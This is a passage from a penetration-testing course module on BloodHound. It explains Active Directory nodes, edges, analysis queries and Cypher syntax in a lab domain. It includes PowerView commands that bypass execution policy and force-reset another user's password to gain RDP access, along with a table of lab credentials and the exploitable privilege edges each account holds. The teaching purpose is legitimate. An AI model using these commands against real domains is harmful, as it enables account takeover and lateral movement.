| [Groups](https://bloodhound.specterops.io/resources/nodes/group) | Used to organize users and computers into logical collections, which can then be used to assign permissions to resources. By assigning permissions to a group, you can easily manage access to resources for multiple users at once. |
| [Computers](https://bloodhound.specterops.io/resources/nodes/computer) | Objects that represent the devices that connect to the network. Each computer object has a unique name and identifier that allows it to be managed and controlled within the domain. |
| [Domains](https://bloodhound.specterops.io/resources/nodes/domain) | A logical grouping of network resources, such as users, groups, and computers. It allows you to manage and control these resources in a centralized manner, providing a single point of administration and security.|
| [GPOs](https://bloodhound.specterops.io/resources/nodes/gpo) | Group Policy Objects, are used to define and enforce a set of policies and settings for users and computers within an Active Directory domain. These policies can control a wide range of settings, from user permissions to network configurations.|
| [OUs](https://bloodhound.specterops.io/resources/nodes/ou) | Organizational Units, are containers within a domain that allow you to group and manage resources in a more granular manner. They can contain users, groups, and computers, and can be used to delegate administrative tasks to specific individuals or groups.|
| [Containers](https://bloodhound.specterops.io/resources/nodes/container) | Containers are similar to OUs, but are used for non-administrative purposes. They can be used to group objects together for organizational purposes, but do not have the same level of administrative control as OUs. |

We will briefly describe each node type and discuss some essential elements to consider. We will share reference links to the official BloodHound documentation, where all the nodes' details, properties, and descriptions are available.

----

## Nodes Elements

The `Node Info` tab displays specific information for each node type, categorized into various areas. We will highlight similarities shared among different types of nodes.

## [Users](https://bloodhound.specterops.io/resources/nodes/user)

The following example shows the sections for the `user` node type: 

![BloodHound interface showing node info for PETER@INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Group Membership, Local Admin Rights, Execution Rights, Outbound Object Control, and Inbound Control Rights.](images/module-69-040.jpg)


| **Category** | **Description** |
| ----- | ----- |
| Overview | General information about the object. |
| Node Properties | This section displays default information about the node |
| Extra Properties | This section displays some other information about the node, plus all other non-default, string-type property values from Active Directory if you used the –CollectAllProperties flag.
| Group Membership | This section displays stats about Active Directory security groups the object belongs to. |
| Local Admin Rights | Displays where the object has admin rights |
| Execution Rights | Refers to the permissions and privileges a user,  group, or computer has to execute specific actions or commands on the network. This can include RDP access, DCOM execution, SQL Admin Rights, etc. |
| Outbound Object Control | Visualize the permissions and privileges that a user, group, or computer has over other objects in the AD environment |
| Inbound Control Rights | Visualize the permissions and privileges of other objects (users, groups, domains, etc.) over a specific AD object. |

Within the node info tab, we can identify where this user is an administrator, what other object it controls, and more.

![GIF showcasing the Node Info on an object.](images/module-69-039.gif)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> For the following <code>node types</code>, we will only describe the sections that are unique for each one. </p>
    </div>
</div>

## [Computers](https://bloodhound.specterops.io/resources/nodes/computer)

The following example shows the sections for the `computer` node type: 

![BloodHound interface showing node info for WS01.INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Local Admins, Inbound Execution Rights, Group Membership, Local Admin Rights, Outbound Execution Rights, Inbound Control Rights, and Outbound Object Control.](images/module-69-038.jpg)

| **Category** | **Description** |
| ----- | ----- |
| Local Admins | Refers to the users, groups, and computers granted local administrator privileges on the specific computer. | 
| Inbound Execution Rights | Display all the objects (users, groups, and computers) that have been granted execution rights on the specific computer | 
| Outbound Execution Rights | Refers to the rights of the specific computer to execute commands or scripts on other computers or objects in the network. | 

## [Groups](https://bloodhound.specterops.io/resources/nodes/group)

The following example shows the sections for the `Groups` node type: 

![BloodHound interface showing node info for ITSECURITY@INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Group Members, Group Membership, Local Admin Rights, Execution Rights, Outbound Object Control, and Inbound Control Rights.](images/module-69-037.jpg)

| **Category** | **Description** |
| ----- | ----- |
| Group Members | Refers to the users, groups, and computer members of the specific group. | 

## [Domains](https://bloodhound.specterops.io/resources/nodes/domain)

The following example shows the sections for the `Domains` node type: 

![BloodHound interface showing node info for INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Foreign Members, Inbound Trusts, Outbound Trusts, and Inbound Control Rights.](images/module-69-036.jpg)

| **Category** | **Description** |
| ----- | ----- |
| Foreign Members | Are users or groups that belong to a different domain or forest than the one currently being analyzed |
| Inbound Trusts | Refers to trust relationships where another domain or forest trusts the current domain. This means that the users and groups from the trusted domain can access resources in the current domain and vice versa. | 
| Outbound Trusts | Refers to trust relationships where the current domain or forest trusts another domain. This means that the users and groups from the current domain can access resources in the trusted domain and vice versa. | 

In the Domain Overview section, we had an option named `Map OU Structure`. This one is helpful if we want a high-level overview of the Active Directory and how it is organized.

![GIF showcasing the Map OU Structure.](images/module-69-035.gif)

## [Organizational Units (OUs)](https://bloodhound.specterops.io/resources/nodes/ou)

The following example shows the sections for the `OU` node type: 

![BloodHound interface showing node info for WORKSTATIONS@INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Affecting GPOs, and Descendant Objects.](images/module-69-034.jpg)

| **Category** | **Description** |
| ----- | ----- |
| Affecting GPOs | Refers to the group policy objects (GPOs) affecting the specific OU or container. | 
| Descendant Objects | Refers to all objects located within a specific OU or container in the Active Directory (AD) environment. |

## [Containers](https://bloodhound.specterops.io/resources/nodes/container)

The following example shows the sections for the `Containers` node type: 

![BloodHound interface showing node info for ADMINSDHOLDER@INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Affecting GPOs, and Descendant Objects.](images/module-69-033.jpg)

## [GPOs](https://bloodhound.specterops.io/resources/nodes/gpo)

The following example shows the sections for the `GPO` node type: 

![BloodHound interface showing node info for DEFAULT DOMAIN POLICY@INLANEFREIGHT.HTB. Sections include Overview, Node Properties, Extra Properties, Affected Objects, and Inbound Control Rights.](images/module-69-032.jpg)

| **Category** | **Description** |
| ----- | ----- |
| Affected Objects | Refers to the users, groups, and computers affected by the specific group policy object (GPO) in the Active Directory (AD) environment. | 

If we want to know which objects are affected by a GPO, we can quickly do this from here, as we can see in the following image:

![GIF showcasing the User objects in a GPO.](images/module-69-031.gif)

## Next Steps

We can use the BloodHound official documentation for more information about each property. 

In the next section, we will discuss Edges and see some attacks. We will also be able to use this section to practice and attack different BloodHound edges.

----

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Questions:</b> If you are using PwnBox, an option to transfer the file is to open this section within PwnBox and download the file. </p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Answers:</b> Do not include the domain name in your answers. </p>
    </div>
</div>


# Edges 

BloodHound uses edges to represent the relationships between objects in the Active Directory (AD) environment. These relationships can include user-to-user, user-to-group, group-to-group, user-to-computer, and many others. Each edge represents a line that connects two objects, with the direction of the line indicating the direction of the relationship.

![Diagram showing DOMAIN ADMINS@INLANEFREIGHT.HTB with AdminTo relationship to WS01.INLANEFREIGHT.HTB.](images/module-69-044.jpg)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Example:</b> <code>Domain Admins</code> has the <code>AdminTo</code> edge on <code>WS01</code>.</p>
    </div>
</div>

Edges represent the privileges, permissions, and trust relationships between objects in an AD environment. These edges create a graph representation of the AD environment, allowing red and blue teamers to visualize and quickly analyze the relationships between objects. This can be useful in identifying potential security vulnerabilities, such as users with excessive privileges or access to the sensitive server. It can also help determine the possible attack paths that adversaries can use to move laterally and escalate privileges.

In this section, we will explore how to abuse edges.

---- 

## List of Edges 

The following is a list of the edges available for Active Directory in BloodHound:

| | List of Edges | |
| ----- | ----- | ----- | 
| [AdminTo](https://bloodhound.specterops.io/resources/edges/admin-to) | [MemberOf](https://bloodhound.specterops.io/resources/edges/member-of) | [HasSession](https://bloodhound.specterops.io/resources/edges/has-session) |
| [ForceChangePassword](https://bloodhound.specterops.io/resources/edges/force-change-password) | [AddMembers](https://bloodhound.specterops.io/resources/edges/add-member) | [AddSelf](https://bloodhound.specterops.io/resources/edges/add-self) |
| [CanRDP](https://bloodhound.specterops.io/resources/edges/can-rdp) | [CanPSRemote](https://bloodhound.specterops.io/resources/edges/can-ps-remote) | [ExecuteDCOM](https://bloodhound.specterops.io/resources/edges/execute-dcom) | 
| [SQLAdmin](https://bloodhound.specterops.io/resources/edges/sql-admin) | [AllowedToDelegate](https://bloodhound.specterops.io/resources/edges/allowed-to-delegate) | [DCSync](https://bloodhound.specterops.io/resources/edges/dc-sync) |
| [GetChanges](https://bloodhound.specterops.io/resources/edges/get-changes) | [GetChangesAll](https://bloodhound.specterops.io/resources/edges/get-changes-all) | [GenericAll](https://bloodhound.specterops.io/resources/edges/generic-all) | [WriteDacl](https://bloodhound.specterops.io/resources/edges/write-dacl) | 
| [GenericWrite](https://bloodhound.specterops.io/resources/edges/generic-write) | [WriteOwner](https://bloodhound.specterops.io/resources/edges/write-owner) | [WriteSPN](https://bloodhound.specterops.io/resources/edges/write-spn) | 
| [Owns](https://bloodhound.specterops.io/resources/edges/owns) | [AddKeyCredentialLink](https://bloodhound.specterops.io/resources/edges/add-key-credential-link) | [ReadLAPSPassword](https://bloodhound.specterops.io/resources/edges/read-laps-password) |
| [ReadGMSAPassword](https://bloodhound.specterops.io/resources/edges/read-gmsa-password) | [Contains](https://bloodhound.specterops.io/resources/edges/contains) | [AllExtendedRights](https://bloodhound.specterops.io/resources/edges/all-extended-rights) |
| [GPLink](https://bloodhound.specterops.io/resources/edges/gp-link) | [AllowedToAct](https://bloodhound.specterops.io/resources/edges/allowed-to-act) | [AddAllowedToAct](https://bloodhound.specterops.io/resources/edges/add-allowed-to-act) | [SyncLAPSPassword](https://bloodhound.specterops.io/resources/edges/sync-laps-password) | [HasSIDHistory](https://bloodhound.specterops.io/resources/edges/has-sid-history) |
| [WriteAccountRestrictions](https://bloodhound.specterops.io/resources/edges/write-account-restrictions) | | 

## How to abuse an edge 

An edge will allow us to move from one object to another. Let’s look at the following example. We are conducting an internal pentest, and the company provided us with `Grace`’s credentials. Our goal is to get access to `SRV01`. We executed SharpHound and used the pathfinding option to see if there was a path from `Grace` to `SRV01`, and we got the following result:

![Diagram showing GRACE@INLANEFREIGHT.HTB as a member of PASSWORDRESET@INLANEFREIGHT.HTB. ROSY@INLANEFREIGHT.HTB has ForceChangePassword relationship with PASSWORDRESET and CanRDP relationship with SRV01.INLANEFREIGHT.HTB.](images/module-69-043.jpg)

Although `Grace` does not have direct privileges to connect to `SRV01`, Grace is a member of the `PasswordReset` group, which has privileges to change Rosy's account password. Rosy has privileges to connect to `SRV01` via `RDP`. 

To abuse these edges, we need to change the password to the user Rosy and use his account to connect to `SRV01`. We don't need to do anything with the first edge, `MemberOf`, because being members of the `PasswordReset` group, we inherit its privileges, therefore we only need to worry about abusing the `ForceChangePassword` edge and then connect via RDP to the target machine. 

If we don't know how to abuse an edge, we can right-click the edge and see the help provided in BloodHound. 

![GIF showcasing the Help menu of an Edge.](images/module-69-042.gif)

Let's do the same for `ForceChangePassword`:

![Help window for ForceChangePassword in BloodHound. Shows PowerShell commands to convert a password to a secure string and set a domain user password. Tabs for Info, Abuse Info, Opsec Considerations, and References.](images/module-69-041.jpg)

The `Abuse Info tab` said we had two methods to abuse this edge. The first is to use the built-in net.exe binary in Windows (e.g., `net user rosy NewRossyCreds! /domain`) or use PowerView or SharpView function `Set-DomainUserPassword`. Both methods have their opsec consideration.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> <code>Opsec Consideration</code> refers to the potential risks an attack may pose. We can relate to how easy it would be to detect the attack we are executing. It is important to read the Opsec Consideration tab if we want to go under the radar.</p>
    </div>
</div>

Let's use PowerView to change Rosy's password using the Grace account. 

#### Import PowerView Module
```powershell
PS C:\htb> Set-ExecutionPolicy Bypass -Force
PS C:\htb> Import-Module C:\tools\PowerView.ps1
```

Create a PSCredential object with Grace's credentials:

```powershell
PS C:\htb> $SecPassword = ConvertTo-SecureString 'Password11' -AsPlainText -Force
PS C:\htb> $Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\grace', $SecPassword)
```

Then create a secure string object for the password we want to set to Rosy:

```powershell
PS C:\htb> $UserPassword = ConvertTo-SecureString 'NewRossyCreds!' -AsPlainText -Force
```

Use the function `Set-DomainUserPassword` with the option `-Identity`, which corresponds to the account we want to change its password (rosy), add the option `-AccountPassword` with the variable that has the new password, use the option `-Credential` to execute this command using Grace's credentials. Finally, set the option `-Verbose` to see if the change was successful.

```powershell
PS C:\htb> Set-DomainUserPassword -Identity rosy -AccountPassword $UserPassword -Credential $Cred -Verbose
VERBOSE: [Get-PrincipalContext] Using alternate credentials
VERBOSE: [Set-DomainUserPassword] Attempting to set the password for user 'rosy'
VERBOSE: [Set-DomainUserPassword] Password for user 'rosy' successfully reset
```

We can now connect via RDP to `SRV01` using `Rosy` account.

## BloodHound Playground 

One of the things we wanted to achieve with this BloodHound module was to create a playground to test as many BloodHound edges as possible. This is because sometimes we want to try a concept before applying it in a Pentest or understand why a specific command fails during a CTF. So we created multiple vulnerabilities in this lab for these tests and practiced as many edges as we wanted. 

The following table contains a list of credentials and the edges that can be exploited.

| **Username** | **Password** | **Edge** | **Target**|
| ----- | ----- | ----- | ----- |
| grace | Password11 | ForceChangePassword | rosy |
| rosy | Password99 | CanRDP, CanPSRemote, ExecuteDCOM | SRV01 |
| sarah | Password12 | AdminTo | SRV01 |
| martha | Password13 | AddMembers | ITManagers |
| victor | Password14 | AddSelf | ITManagers |
| ester | Password15 | AllowedToDelegate | SRV01 |
| peter | Licey2023 | DCSync | INLANEFREIGHT |
| pedro | Password17 | GenericAll (User) | ester |
| pedro | Password17 | GenericAll (Group) | ITAdmins |
| pedro | Password17 | GenericAll (Computer) | WS01 |
| pedro | Password17 | GenericAll (Domain) | INLANEFREIGHT |
| carlos | Password18 | WriteDacl (User) | juliette |
| carlos | Password18 | WriteDacl (Group) | FirewallManagers |
| carlos | Password18 | WriteDacl (Computer) | SRV01 |
| carlos | Password18 | WriteDacl (Domain) | INLANEFREIGHT |
| indhi | Password20 | WriteOwner (User) | juliette |
| indhi | Password20 | WriteOwner (Group) | FirewallManagers |
| indhi | Password20 | WriteOwner (Computer) | SRV01 |
| indhi | Password20 | WriteOwner (Domain) | INLANEFREIGHT |
| svc_backups | BackingUpSecure1 | WriteDacl | BACKUPS (GPO) |
| svc_backups | BackingUpSecure1 | WriteOwner | BACKUPS (GPO) |
| svc_backups | BackingUpSecure1 | GenericWrite | BACKUPS (GPO) |
| indhi | Password20 | WriteSPN | nicole |
| nicole | Password21 | GenericWrite | albert |
| sarah | Password12 | AddKeyCredentialLink | indhi |
| elieser | Password22 | Owns (User) | nicole |
| daniela | Password23 | AddKeyCredentialLink | SRV01 |
| cherly | Password24 | ReadLAPSPassword | LAPS01 |
| cherly | Password24 | ReadGMSAPassword | svc_devadm |
| elizabeth | Password26 | AllExtendedRights (User) | elieser | 
| gil | Password28 | AddAllowedToAct | DC01 | 

To find the attack path use the search box and the path-finding option. 

![GIF showcasing the Start node and Target node.](images/module-69-045.gif)

## Next Steps

This is a useful section to learn if you need to practice any BloodHound attack vector. Take the time to practice and come back to this section when you need to refresh any concept. 

In the following section, we will see some additional options that BloodHound offers to analyze the information and look for methods to achieve our goal.

----

## Exercises

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><b>Neo4j Database Credentials:</b> User: <code>neo4j</code> Password: <code>Password123</code>. </p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><b>Lab:</b> There are 3 active machines in this lab to practice: WS01, SRV01 and DC01. </p>
    </div>
</div>


# Analyzing BloodHound Data
---

All of the AD enumeration data we collect is only useful if we know how to analyze it and use it to find misconfigurations and plan attack paths. Until now, we have used `SharpHound` ingestor to obtain all of this information, including user and computer properties, sessions, local admin rights, remote access privileges, etc. We can sort through this data and plan targeted attacks, but `BloodHound` provides a powerful tool to visualize links between all the data points we have collected so far. This can help plan an initial escalation/attack path or provide extra value to a client by finding more paths to obtain the "keys to the kingdom" or finding other misconfigurations or privilege issues that, once fixed, will further strengthen their AD environment.

----

## Mapping out INLANEFREIGHT.HTB

Once the data is imported into `BloodHound`, we can begin our review from the top down. Let's start with an overall domain analysis by typing `domain:INLANEFREIGHT.HTB` into the search bar.

![BloodHound interface showing node info for INLANEFREIGHT.HTB. Overview includes Users (34), Groups (60), Computers (7), OUs (6), GPOs (5). Node Properties display Object ID and Domain Functional Level (2016). Extra Properties include distinguished name and creation date.](images/module-69-054.jpg)

From the results of the query, we can see the following information about the `INLANEFREIGHT.HTB` domain:

|**INLANEFREIGHT.HTB**||
|-|-|
| `Domain functional level` | 2016 |
| `Users` | 34 |
| `Groups` | 60 |
| `Computers` | 7 |
| `OUs` | 6 |
| `GPOs` | 5 |

This is a relatively small domain (and not 100% realistic with the few computers), but it gives us enough data to work with. The [domain functional level 2016](https://docs.microsoft.com/en-us/windows-server/identity/ad-ds/active-directory-functional-levels) makes us think that there may not be legacy servers in the domain (though they may still exist). 

The next step is to look at the `Domain Users` group and see the rights the group has. This is important because every user in the domain will inherit any rights granted to this group, meaning that even a minor misconfiguration could have a major effect on the domain's security.

![Dashboard for DOMAIN USERS@INLANEFREIGHT.HTB: 2 sessions, 9 high-value targets, 31 direct and unrolled members, 0 foreign members, 3 first-degree memberships, 5 unrolled memberships.](images/module-69-053.jpg)

Domain users have sessions on 2 hosts in the domain, have 31 direct members, and belong to 45 groups due to nested group membership. If we go to the `Local Admin Rights` section we see that it says we have 0, this is because the `Domain Users` group is not a member of the `Administrators` group on any of the machines. However, if we navigate to the `Outbound Object Control` section and click `Transitive Object Control`, we will see all the objects over which we, as `Domain Users`, have control.

![Network diagram for DOMAIN USERS@INLANEFREIGHT.HTB showing connections to SRV01, ELIJESER, USERS, EVERYONE, AUTHENTICATED USERS, CERTIFICATE SERVICE DCOM ACCESS, and PRE-WINDOWS 2000 COMPATIBLE ACCESS with various relationships like MemberOf and GenericWrite.](images/module-69-052.jpg)

Next, we can click on the `pathfinding` button and enter `DOMAIN USERS@INLANEFREIGHT.HTB` in the top field and `DOMAIN ADMINS@INLANEFREIGHT.HTB` in the bottom to see if we have any direct paths to Domain Admin for all users. The query returns no data, which means a path does not exist.

Next, we can start running some of the `Pre-Built Analytics Queries` to find additional interesting information. 

It is a good idea to obtain a list of all `Domain Admins`. Here we see 3 direct members of the group and 4 unrolled members due to the `peter` user being a member of the nested group `ITSecurity`. 

![Network diagram for DOMAIN-ADMINS@INLANEFREIGHT.HTB showing MemberOf connections to PETER, ITSECURITY, DAVID, JULIO, and ADMINISTRATOR.](images/module-69-051.jpg)

Next, look at the `Find Shortest Paths to Domain Admins` query. This returns a few paths.  We can see some paths from users who are not members of the "Domain Admins" group. User `Gil` has `AddAllowedToAct` privileges on domain controller `DC01`, user `Pedro` has `GenericAll` permissions on container `Users`, `Sarah` can gain control of user `Pedro` and service account `svc_backups` has control over a GPO that is applied on domain controllers.

![Complex network diagram for DOMAIN ADMINS@INLANEFREIGHT.HTB showing connections with various users and groups like ADMINISTRATORS, ITSECURITY, DOMAIN CONTROLLERS, and policies with relationships such as MemberOf, Contains, GenericWrite, and AddKeyCredentialLink.](images/module-69-050.jpg)

Other interesting queries include:

| **Query**                                                 | **Result**                                                       |
| ----------------------------------------------------- | ------------------------------------------------------------ |
| `Find Principals with DCSync Rights`                    | Find accounts that can perform the [DCSync](https://adsecurity.org/?p=1729) attack, which will be covered in a later module. |
| `Users with Foreign Domain Group Membership`            | Find users that belong to groups in other domains. This can help mount cross-trust attacks. |
| `Groups with Foreign Domain Group Membership`           | Find groups that are part of groups in other domains. This can help mount cross-trust attacks. |
| `Map Domain Trusts`                                     | Find all trust relationships with the current domain.        |
| `Shortest Paths to Unconstrained Delegation Systems`    | Find the shortest path to hosts with [Unconstrained Delegation](https://adsecurity.org/?p=1667). |
| `Shortest Paths from Kerberoastable Users`              | Show the shortest path to Domain Admins by selecting from all users in a dropdown that can be subjected to a [Kerberoasting](https://attack.mitre.org/techniques/T1558/003/) attack. |
| `Shortest Path from Owned Principals`                   | If we right-click a node and select `Mark user as owned` or `Mark computer as owned`, we can then run this query to see how far we can go from any users/computers that we have marked as "owned".  This can be very useful for mounting further attacks. |
| `Shortest Paths to Domain Admins from Owned Principals` | Find the shortest path to Domain Admin access from any user or computer marked as "owned". |
| `Shortest Paths to High-Value Targets`                  | This will give us the shortest path to any objects that `BloodHound` already considers a high-value target. It can also be used to find paths to any objects that we right-click on and select Mark X as High Value. |

----

## Finding Sessions

BloodHound indicates the sessions we collect in the `Database Info` tab. We can also see the active sessions in nodes such as users, groups, or computers. 

![Dashboard for DOMAIN ADMINS@INLANEFREIGHT.HTB: 1 session, 8 high-value targets, designated domain administrators, admin count true, with object ID and distinguished name details.](images/module-69-049.jpg)

In the image above, we can see that we have captured a session from the `Domain Admins` group. Clicking on the session number will show us the computer to which the user member of the `Domain Admins` group was connected during the enumeration:

![Dashboard for DOMAIN ADMINS@INLANEFREIGHT.HTB: 1 session, 8 high-value targets, admin details, connection from JULIO to DC01 with HasSession and MemberOf links.](images/module-69-048.jpg)

Similarly, we can find sessions for other users searching in groups or on computers. In the cypher query section, we will learn tricks to help us search for specific relationships in BloodHound.

----

## Owned Principals

BloodHound's `Mark as Owned` feature allows a user to mark a node as owned or controlled, indicating that the node is under their control. This feature is particularly useful for Red Team assessments as it allows them to mark nodes they have compromised or have control over, and quickly identify other nodes in the environment they may be able to target.

To use `Mark as Owned`, a user can simply right-click on a node in the BloodHound interface and select `Mark as Owned`. The node will then be marked with a skull icon, indicating that it is owned.

![Dashboard for HTB-STUDENT@INLANEFREIGHT.HTB: 1 session, 30 sibling objects, 0 high-value targets, 2 inbound GPOs, with display name, object ID, and last password change details.](images/module-69-047.jpg)

Now we can go to the Analysis tab and select `Shortest Path from Owned Principals` and we can see what activities to perform with the users, group or teams that we have compromised.

![Analysis dashboard for HTB-STUDENT@INLANEFREIGHT.HTB: Kerberos interaction options, shortest paths analysis, connections to SRV01 and WS01 with AdminTo and CanPSRemote links.](images/module-69-046.jpg)

## Next Steps

We have now seen how `BloodHound` works, how to ingest data and import it into the GUI tool, find interesting information and perform pathfinding, and use pre-built queries to assess the security posture of the domain. It is worth practicing all aspects of the tool with the provided `INLANEFREIGHT.HTB` data.

Before writing custom queries, we will walk through a few exercises to further analyze the data and test our understanding of the tool. 

----

## Exercises

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Questions:</b> If you are using PwnBox, an option to transfer the file is to open this section within PwnBox and download the file. </p>
    </div>
</div>


# Cypher Queries
----

As mentioned earlier, `BloodHound` uses the graph database [Neo4j](https://en.wikipedia.org/wiki/Neo4j) with [Cypher Query Language](https://neo4j.com/developer/cypher/) to analyze relationships, not a relational database like MSSQL and other databases. Cypher is based on SQL but was designed and optimized for [graph theory](https://en.wikipedia.org/wiki/Graph_theory). In graph theory, data is structured as nodes and relationships to show how objects are connected and related. `BloodHound` uses Cypher to identify relationships among the hundreds or thousands of objects that may be present in a domain environment. Cypher was initially developed with the graph database `Neo4j`, which BloodHound uses to store data collected via the `SharpHound` ingestor, but was made open source in 2015 through [openCypher](https://www.opencypher.org/). 

`BloodHound` comes with many powerful pre-built queries and supports custom queries. By understanding Cypher, we can manipulate and examine BloodHound data in greater detail to better understand AD environments. This will enable us to identify relationships that attackers could exploit, which may have otherwise gone unnoticed for months or years. Armed with all built-in tools, tools such as `PowerView` and `BloodHound` with the ability to extend them to bend them to meet our needs, allowing for the extraction of data and identifying misconfigurations that others miss, will set us apart from other security professionals.

Instead of relying solely on the tool to detect obvious issues, we can leverage it to identify more nuanced and complex scenarios. By doing so, we can offer our clients added value and establish a trusted advisor relationship with them.

Before diving into some ways to extend `BloodHound with custom Cypher queries`, let's look at Cypher syntax to understand the language better.

----

## Cypher Syntax

The syntax of the Cypher query language is based on ASCII art, making it highly visual and easy to read. Cypher shows patterns of notes and relationships. It also includes filters based on labels and properties. To better understand how it works, let's start the neo4j database and connect to the database using the browser. Navigate to [http://localhost:7474/browser/](http://localhost:7474/browser/).

We need to ensure that we import BloodHound data through the BloodHound application. We can download a BloodHound.zip from resources and upload it to BloodHound. 

Once we upload the database and connect to the Neo4j web console, we can execute the following query:

#### Cypher query to return all users
```shell
MATCH (u:User) RETURN u
```

![GIF showcasing the execution of a query in neo4j.](images/module-69-055.gif)

This query uses the `MATCH` keyword to find all nodes labeled as `User` in the graph. We then use the `RETURN` keyword to return all the nodes found. Let's examine another query:

#### Cypher query to return the user peter
```shell
MATCH (u:User {name:"PETER@INLANEFREIGHT.HTB"}) RETURN u
```

The above query uses the `MATCH` keyword to find the user with the property `name` equal to `PETER@INLANEFREIGHT.HTB` and returns the user. 

We can do the same query in a different way.

#### Cypher query to return the user peter
```shell
MATCH (u:User) WHERE u.name = "PETER@INLANEFREIGHT.HTB" RETURN u
```

Let's see one last example and include relationships. We will query which group the user `peter` is `MemberOf` and save it to a variable named `peterGroups`. 

#### Cypher query to return peter's group membership.
```shell
MATCH (u:User {name:"PETER@INLANEFREIGHT.HTB"})-[r:MemberOf]->(peterGroups) 
RETURN peterGroups
```

![Neo4j browser showing query results for PETER@INLANEFREIGHT.HTB with MemberOf relationships to ITSECURITY and DOMAIN USERS. Node properties include admin count true, distinguished name, and domain details.](images/module-69-057.jpg)

---- 

## Cypher Attributes - Definitions

Let's see a graphical representation of a query and its components:

![Diagram illustrating a Cypher query: MATCH (n:User {name:'PETER@INLANEFREIGHT.HTB'})-[r:MemberOf]->(g:Group) RETURN g. Highlights nodes, relationships, labels, properties, and variables.](images/module-69-056.png)


| Attribute | Definition |
| ----- | ----- |
| `Nodes` | Represented with parentheses around the corresponding attributes and information.  |
| `Variable` | A placeholder represents a node or a relationship in a query. For example, in the query `MATCH (n:User) RETURN n`, the variable `n` represents the node labeled `User`. |
| `Relationships` | Depicted by dashes and arrows, with the relationship type in brackets. These show the direction of the relationship. Ex: `->` shows a relationship going one way, while `-` depicts a relationship going in both directions. In `BloodHound`, relationships are usually shown toward other privileges. |
| `Label` | Used to group nodes based on their properties or characteristics. Labels are denoted by a colon `:` and are added to a variable. For example, in the query `MATCH (n:User) RETURN n`, the label `User` is used to group nodes with a user's characteristics. | 
| `Property` | Used to store additional information about a node or a relationship and is denoted by a curly brace `{}`. For example, in the query `MATCH (n:User {name:"PETER@INLANEFREIGHT.HTB", enabled:TRUE}) RETURN n`, the properties `name` and `enabled` are associated with the node `n` to store additional information about the user. |

----

## Playing with the Graph

We can also display the relationship between the User and the Group by returning all variables `n,r,g`: 

#### Cypher query to return the user peter MemberOf relationship
```shell
MATCH (n:User {name:"PETER@INLANEFREIGHT.HTB"})-[r:MemberOf]->(g:Group) 
RETURN n,r,g
```

![GIF showcasing an execution of query to obtain the groups of the user Peter is part of in neo4j.](images/module-69-058.gif)

To do this graph in the BloodHound application, we can use the `Raw Query` bar, but We will need to add another variable, `p`, and wrap the query inside it, as follow: 

#### Cypher query to return the user peter MemberOf relationship
```shell
MATCH p=((n:User {name:"PETER@INLANEFREIGHT.HTB"})-[r:MemberOf]->(g:Group)) 
RETURN p
```

![GIF showcasing an execution of query to obtain the groups of the user Peter is part of in BloodHound.](images/module-69-059.gif)
 
----

## Cypher Keywords

Like SQL, Cypher uses keywords for specifying patterns, filtering, and returning results. The most common keywords are `MATCH`, `WHERE`, and `RETURN`. 

|**Keyword**|**Description**|
|-|-|
| `MATCH` | Used before describing the search pattern for finding one or more nodes or relationships. |
| `WHERE` | Used to add more constraints to specific patterns or filter out unwanted patterns. |
| `RETURN` | Used to specify the results format and organizes the resulting data. We can return results with specific properties, lists, ordering, etc. |

Consider the following example query:

#### Return Peter's MemberOf relationships
```shell
MATCH p=((u:User {name:"PETER@INLANEFREIGHT.HTB"})-[r:MemberOf*1..]->(g:Group)) 
RETURN p
```

![Graph showing PETER@INLANEFREIGHT.HTB with MemberOf connections to groups like DOMAIN USERS, ITSECURITY, DOMAIN ADMINS, and others. Includes a raw query at the bottom.](images/module-69-060.jpg)

Here we assign the variables `u` and `g` to User and Group, respectively, and tell `BloodHound` to find matching nodes using the `MemberOf` relationship (or edge). We are using something new, `1..*`, in this query. In this case, it indicates that the path can have a minimum depth of 1 and a maximum depth of any number. The `*` means that there is no upper limit on the depth of the path. This allows the query to match paths of any depth that start at a node with the label `User` and traverse through relationships of type `MemberOf` to reach a node with the label `Group`.

We can also use a specific number instead of `*` to specify the maximum depth of the path. For example, `MATCH p=(n:User)-[r1:MemberOf*1..2]->(g:Group)` will match paths with a minimum depth of `1` and a maximum depth of `2`, meaning that the user must traverse through precisely one or two "MemberOf" relationships to reach the group node.
 
Back to the query, the result is assigned to the variable `p` and will return the result of each path that matches the pattern we specified.

Let's play a little bit with this query, and instead of showing both paths, let's match a path where the first group's name contains the substring `ITSECURITY`:

#### Find a path where the first group's name contains ITSECURITY
```shell
MATCH p=(n:User)-[r1:MemberOf*1..]->(g:Group)
WHERE nodes(p)[1].name CONTAINS 'ITSECURITY'
RETURN p
```

We have two nodes in the first group, `Domain Users` and `ITSECURITY`. The part `nodes(p)[1].name` refers to the name property of the first node in the path `p` obtained from the variable `nodes(p)`. We use the `CONTAINS` keyword only to return the path where the first group's name contains the substring `ITSECURITY`.

Instead of the `CONTAINS` keyword, we can also use the `=~` operator to check if a string matches a `regular expression`. To match a path where the first group's name contains the substring `ITSECURITY`, we can use the following query: 

#### Find a path where the first group's name contains ITSECURITY
```shell
MATCH p=(n:User)-[r1:MemberOf*1..]->(g:Group)
WHERE nodes(p)[1].name =~ '(?i)itsecurity.*'
RETURN p
```

![Graph showing PETER@INLANEFREIGHT.HTB with MemberOf connections to ITSECURITY, DOMAIN ADMINS, ADMINISTRATORS, and DENIED RODC PASSWORD REPLICATION GROUP. Includes a raw query at the bottom.](images/module-69-061.jpg)

We used two elements of a regular expression `(?i)` tells the regular expression engine to ignore the case of the characters in the pattern, and `.*` to match any number of characters. 

<div class="card bg-light">
    <div class="card-body">
